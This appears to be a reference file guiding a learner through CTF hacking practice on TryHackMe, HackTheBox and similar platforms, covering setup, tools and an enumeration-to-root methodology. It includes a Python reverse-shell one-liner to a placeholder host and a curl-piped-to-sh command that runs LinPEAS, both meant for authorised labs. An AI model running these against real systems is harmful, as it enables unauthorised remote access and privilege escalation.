# CTF & Hacking Practice — Environment Reference

**Purpose:** When the user wants to practice hands-on hacking via CTF platforms (THM, HTB, OverTheWire, PicoCTF).

---

## Platform Decision Tree

| Situation | Best Platform | Why |
|-----------|--------------|-----|
| Complete beginner | TryHackMe "Pre-Security" or "Complete Beginner" paths | Guided, room-by-room, built-in VM |
| Some fundamentals | TryHackMe "Jr Penetration Tester" / "Offensive Pentesting" | Structured progression, good writeups available |
| Comfortable with methodology | HackTheBox "Starting Point" → "Machines" | Unguided, realistic, requires VPN + own tools |
| Web app focus | PortSwigger Web Security Academy (free) | Best for SQLi, XSS, CSRF, auth flaws |
| CTF competition | PicoCTF (beginring), CTFtime.org (competitive) | Wargame-style, time-boxed |

---

## TryHackMe Setup (Browser Required)

THM requires browser interaction:
1. Sign up at tryhackme.com
2. Choose a learning path (recommend: "Pre-Security" → "Complete Beginner" → "Jr Penetration Tester")
3. Each room has a browser-based attack box (no local tools needed)
4. Connect via OpenVPN config file (download from Access page) for network-level access

**Key:** THM rooms explain concepts BEFORE requiring exploitation. Pedagogically sound for building mental models.

---

## TryHackMe Setup (Terminal + SSH — Headless Server)

If using a headless server without browser:
1. Register account on THM (from your local browser)
2. Download the OpenVPN config file from https://tryhackme.com/access
3. Transfer the .ovpn file to the server: `scp ~/Downloads/yourconfig.ovpn user@server:/tmp/`
4. Connect: `sudo openvpn /tmp/yourconfig.ovpn` (requires root)
5. SSH into target machine IP as specified in the room
6. **Limitation:** Web app challenge rooms (XSS, SQLi, HTTP) still need a browser. CLI-only rooms (enumeration, privesc, crypto) work fine.

---

## Core Tools

```bash
# Python-based (pip install --user — no sudo needed)
pip3 install --user pwntools requests pycryptodome beautifulsoup4 scapy impacket

# System packages (require sudo)
sudo apt install -y nmap ncat hydra john hashcat binwalk exiftool sqlmap gobuster dirb feroxbuster nikto
```

---

## THM Room Methodology (Repeatable Process)

For each room, follow this exact sequence:

1. **Read the room description and learning objectives.** Know what you're looking for.
2. **Deploy the machine and note the IP.**
3. **Nmap scan:** `nmap -sC -sV -oN initial.nmap <IP>` — save everything.
4. **Enumerate each open port:**
   - 80/443: Web → gobuster/dirb, robots.txt, view source, inspect cookies
   - 21: FTP → Try anonymous login, check for interesting files
   - 22: SSH → Note version, try default creds only if room allows
   - 139/445: SMB → `smbclient -L //IP`, `smbmap -H IP`
   - 3306: MySQL → `mysql -u root -p` (try blank password)
5. **Find the initial foothold** (default credential, exposed service, or misconfiguration)
6. **Get user flag** → Read, document
7. **Privilege escalation:** `linpeas.sh` (Linux), `winpeas.exe` (Windows), SUID check, cron jobs, writable paths
8. **Get root flag** → Read, document
9. **Write up your own notes** as if teaching someone (this IS the learning)

---

## HackTheBox Differences

- Minimum guidance. You're expected to figure it out.
- Starting Point (tier 0) is guided — good entry point.
- Active machines release weekly; retired machines have writeups.
- Use `htb-cli` (pip install) for API access to machine info.

---

## Useful Reference Commands

```bash
# Quick directory scan
gobuster dir -u http://<IP> -w /usr/share/wordlists/dirb/common.txt

# Reverse shell one-liner (adjust IP/port)
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("<IP>",<PORT>));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# LinPEAS
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh

# CTF file analysis
file <binary>
strings <binary> | grep -i flag
xxd <binary> | head
binwalk -e <file>
exiftool <image>
```

---

## Progress Tracking

Track in a structured note file. Each completed room should have:
- Room name + platform
- Date completed
- Techniques practiced
- Key commands used
- What was difficult
- How you solved it
